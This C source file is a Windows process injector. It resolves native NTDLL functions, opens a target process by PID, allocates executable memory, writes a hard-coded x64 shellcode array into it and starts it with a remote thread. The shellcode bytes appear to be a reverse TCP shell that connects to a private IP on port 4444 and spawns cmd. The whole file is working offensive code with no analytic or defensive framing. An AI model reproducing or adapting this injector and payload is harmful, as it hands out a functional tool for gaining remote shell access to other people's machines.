#include <windows.h>
#include <stdio.h>

#define STATUS_SUCCESS ((NTSTATUS)0x00000000L) // this is the success code.
// For debugging
#define okay(msg, ...) printf("[+] " msg "\n", ##__VA_ARGS__)
#define info(msg, ...) printf("[i] " msg "\n", ##__VA_ARGS__)
#define warn(msg, ...) printf("[-] " msg "\n", ##__VA_ARGS__)

/* Function Prototypes */

// We need to structure the functions that are not structured, such as POBJECT_ATTRIBUTES and PCLIENT_ID, we get this from VERGILIUS
//0x30 bytes (sizeof)
typedef struct _OBJECT_ATTRIBUTES
{
	ULONG Length;                                                           //0x0
	VOID* RootDirectory;                                                    //0x8
	struct _UNICODE_STRING* ObjectName;                                     //0x10
	ULONG Attributes;                                                       //0x18
	VOID* SecurityDescriptor;                                               //0x20
	VOID* SecurityQualityOfService;                                         //0x28
}OBJECT_ATTRIBUTES, *POBJECT_ATTRIBUTES;

//0x10 bytes (sizeof)
typedef struct _CLIENT_ID
{
	VOID* UniqueProcess;                                                    //0x0
	VOID* UniqueThread;                                                     //0x8
} CLIENT_ID, *PCLIENT_ID ;


// OpenProcess
typedef NTSTATUS(NTAPI* NtOpenProcess)(
	_Out_ PHANDLE ProcessHandle,
	_In_ ACCESS_MASK DesiredAccess,
	_In_ POBJECT_ATTRIBUTES ObjectAttributes,
	_In_opt_ PCLIENT_ID ClientId
	);

typedef NTSTATUS(NTAPI* NtClose)(
	_In_ _Post_ptr_invalid_ HANDLE Handle
	);


typedef struct _PS_ATTRIBUTE
{
	ULONG_PTR Attribute;
	SIZE_T Size;
	union
	{
		ULONG_PTR Value;
		PVOID ValuePtr;
	};
	PSIZE_T ReturnLength;
} PS_ATTRIBUTE, * PPS_ATTRIBUTE;

typedef const OBJECT_ATTRIBUTES* PCOBJECT_ATTRIBUTES;

typedef struct _PS_ATTRIBUTE_LIST
{
	SIZE_T TotalLength;
	PS_ATTRIBUTE Attributes[1];
} PS_ATTRIBUTE_LIST, * PPS_ATTRIBUTE_LIST;

// CreateRemoteThread
typedef NTSTATUS(NTAPI* NtCreateThreadEx)(
	_Out_ PHANDLE ThreadHandle,
	_In_ ACCESS_MASK DesiredAccess,
	_In_opt_ PCOBJECT_ATTRIBUTES ObjectAttributes,
	_In_ HANDLE ProcessHandle,
	_In_ PVOID StartRoutine,
	_In_opt_ PVOID Argument,
	_In_ ULONG CreateFlags, // THREAD_CREATE_FLAGS_*
	_In_ SIZE_T ZeroBits,
	_In_ SIZE_T StackSize,
	_In_ SIZE_T MaximumStackSize,
	_In_opt_ PPS_ATTRIBUTE_LIST AttributeList
	);

// VirtualAlloc
typedef NTSTATUS(NTAPI* NtAllocateVirtualMemory)(
	_In_ HANDLE ProcessHandle,	// hProcess
	_Inout_ _At_(*BaseAddress, _Readable_bytes_(*RegionSize) _Writable_bytes_(*RegionSize) _Post_readable_byte_size_(*RegionSize)) PVOID* BaseAddress, // &rBuffer
	_In_ ULONG_PTR ZeroBits,	// 0
	_Inout_ PSIZE_T RegionSize,	// shellcode size as a POINTER.
	_In_ ULONG AllocationType, // MEM_RESERVE | MEM_COMMIT
	_In_ ULONG PageProtection // PAGE_EXECUTE_READWRITE
	);

// WriteProcessMemory
typedef NTSTATUS(NTAPI* NtWriteVirtualMemory)(
	_In_ HANDLE ProcessHandle,
	_In_opt_ PVOID BaseAddress,
	_In_reads_bytes_(NumberOfBytesToWrite) PVOID Buffer,
	_In_ SIZE_T NumberOfBytesToWrite,
	_Out_opt_ PSIZE_T NumberOfBytesWritten
	);

HMODULE GetMod(
	IN LPCWSTR modName
)	{

		HMODULE hModule = NULL;

info("trying to get a handle to %S", modName);
hModule = GetModuleHandleW(modName);

if (hModule == NULL) {
	warn("failed to get a handle to the module, error: 0x%lx\n", GetLastError());
	return NULL;
}
else {
	okay("got a handle to the module!");
	return hModule;
}
	}

int main(int argc, char* argv[]) {
	NTSTATUS STATUS;
	DWORD PID = 0;
	PVOID rBuffer = NULL;
	HMODULE hNTDLL = NULL;
	HANDLE hThread = NULL;
	HANDLE hProcess = NULL;
	unsigned char shellcode[] =
		"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
		"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
		"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
		"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
		"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
		"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
		"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
		"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
		"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
		"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
		"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
		"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
		"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
		"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
		"\x12\xe9\x57\xff\xff\xff\x5d\x49\xbe\x77\x73\x32\x5f\x33"
		"\x32\x00\x00\x41\x56\x49\x89\xe6\x48\x81\xec\xa0\x01\x00"
		"\x00\x49\x89\xe5\x49\xbc\x02\x00\x11\x5c\xc0\xa8\xe9\x9d"
		"\x41\x54\x49\x89\xe4\x4c\x89\xf1\x41\xba\x4c\x77\x26\x07"
		"\xff\xd5\x4c\x89\xea\x68\x01\x01\x00\x00\x59\x41\xba\x29"
		"\x80\x6b\x00\xff\xd5\x50\x50\x4d\x31\xc9\x4d\x31\xc0\x48"
		"\xff\xc0\x48\x89\xc2\x48\xff\xc0\x48\x89\xc1\x41\xba\xea"
		"\x0f\xdf\xe0\xff\xd5\x48\x89\xc7\x6a\x10\x41\x58\x4c\x89"
		"\xe2\x48\x89\xf9\x41\xba\x99\xa5\x74\x61\xff\xd5\x48\x81"
		"\xc4\x40\x02\x00\x00\x49\xb8\x63\x6d\x64\x00\x00\x00\x00"
		"\x00\x41\x50\x41\x50\x48\x89\xe2\x57\x57\x57\x4d\x31\xc0"
		"\x6a\x0d\x59\x41\x50\xe2\xfc\x66\xc7\x44\x24\x54\x01\x01"
		"\x48\x8d\x44\x24\x18\xc6\x00\x68\x48\x89\xe6\x56\x50\x41"
		"\x50\x41\x50\x41\x50\x49\xff\xc0\x41\x50\x49\xff\xc8\x4d"
		"\x89\xc1\x4c\x89\xc1\x41\xba\x79\xcc\x3f\x86\xff\xd5\x48"
		"\x31\xd2\x48\xff\xca\x8b\x0e\x41\xba\x08\x87\x1d\x60\xff"
		"\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd\x9d\xff\xd5"
		"\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0\x75\x05\xbb"
		"\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff\xd5";

	SIZE_T shellcodesize = sizeof(shellcode);

	if (argc < 2) {
		printf("Usage: process.exe <PID>");
	}

	// For error handling
	/*
	STATUS = NtSomeFunction(Test, Test, Test);
	if (STATUS != STATUS_SUCCESS) {
		warn("[NtFunction] went wrong, error 0x%lx", STATUS);
		return EXIT_FAILURE;
	}
	*/
	PID = atoi(argv[1]);
	// Getting a handle on NTDLL
	hNTDLL = GetMod(L"NTDLL");
	NtOpenProcess kawOpen = (NtOpenProcess)GetProcAddress(hNTDLL, "NtOpenProcess");
	NtCreateThreadEx kawThread = (NtCreateThreadEx)GetProcAddress(hNTDLL, "NtCreateThreadEx");
	NtClose kawClose = (NtClose)GetProcAddress(hNTDLL, "NtClose");
	NtAllocateVirtualMemory kawVirtual = (NtAllocateVirtualMemory)GetProcAddress(hNTDLL, "NtAllocateVirtualMemory");
	NtWriteVirtualMemory kawWrite = (NtWriteVirtualMemory)GetProcAddress(hNTDLL, "NtWriteVirtualMemory");


	// OBJECT ATTRIBUTES is the size structure, so we have to initialize it.
	// ALSO CLIENT_ID holds the PID, so we have to initalize it
	OBJECT_ATTRIBUTES OA = { sizeof(OA), NULL };
	CLIENT_ID CID = { NULL };
	CID.UniqueProcess = (HANDLE)(ULONG_PTR)PID;

	STATUS = kawOpen(&hProcess, PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_CREATE_THREAD, &OA, &CID); // Output is saved into hProcess.
	if (STATUS != STATUS_SUCCESS) {
		warn("[NtOpenProcess] failed to get a handle on the process, error: 0x%lx", STATUS);
		return EXIT_FAILURE;
	}
	okay("Got a handle on process %ld", PID);
	// VirtualAllocEx
	NTSTATUS nt = kawVirtual(hProcess, &rBuffer, 0, &shellcodesize, MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READWRITE);
	if (nt != STATUS_SUCCESS) {
		warn("[NtVirtualAllocEx] failed, error: 0x%lx", nt);
		return EXIT_FAILURE;
	}
	okay("Allocated remote memory at 0x%p with size %zu", rBuffer, shellcodesize);

	// WriteProcessMemory
	STATUS = kawWrite(hProcess, rBuffer, shellcode, sizeof(shellcode), NULL);
	if (STATUS != STATUS_SUCCESS) {
		warn("[NtOpenProcess] failed to get a handle on the process, error: 0x%lx", STATUS);
		return EXIT_FAILURE;
	}

	// CreateRemoteThread
	STATUS = kawThread(&hThread, THREAD_ALL_ACCESS, &OA, hProcess, rBuffer, NULL, 0, 0, 0, 0, NULL);
	if (STATUS != STATUS_SUCCESS) {
		warn("[NtOpenProcess] failed to get a handle on the process, error: 0x%lx", STATUS);
		return EXIT_FAILURE;
	}

	okay("thread created, waiting for thread to finish execution.");
	WaitForSingleObject(hThread, INFINITE);
	okay("thread finished execution.");

	STATUS = kawClose(hThread);
	STATUS = kawClose(hProcess);

}
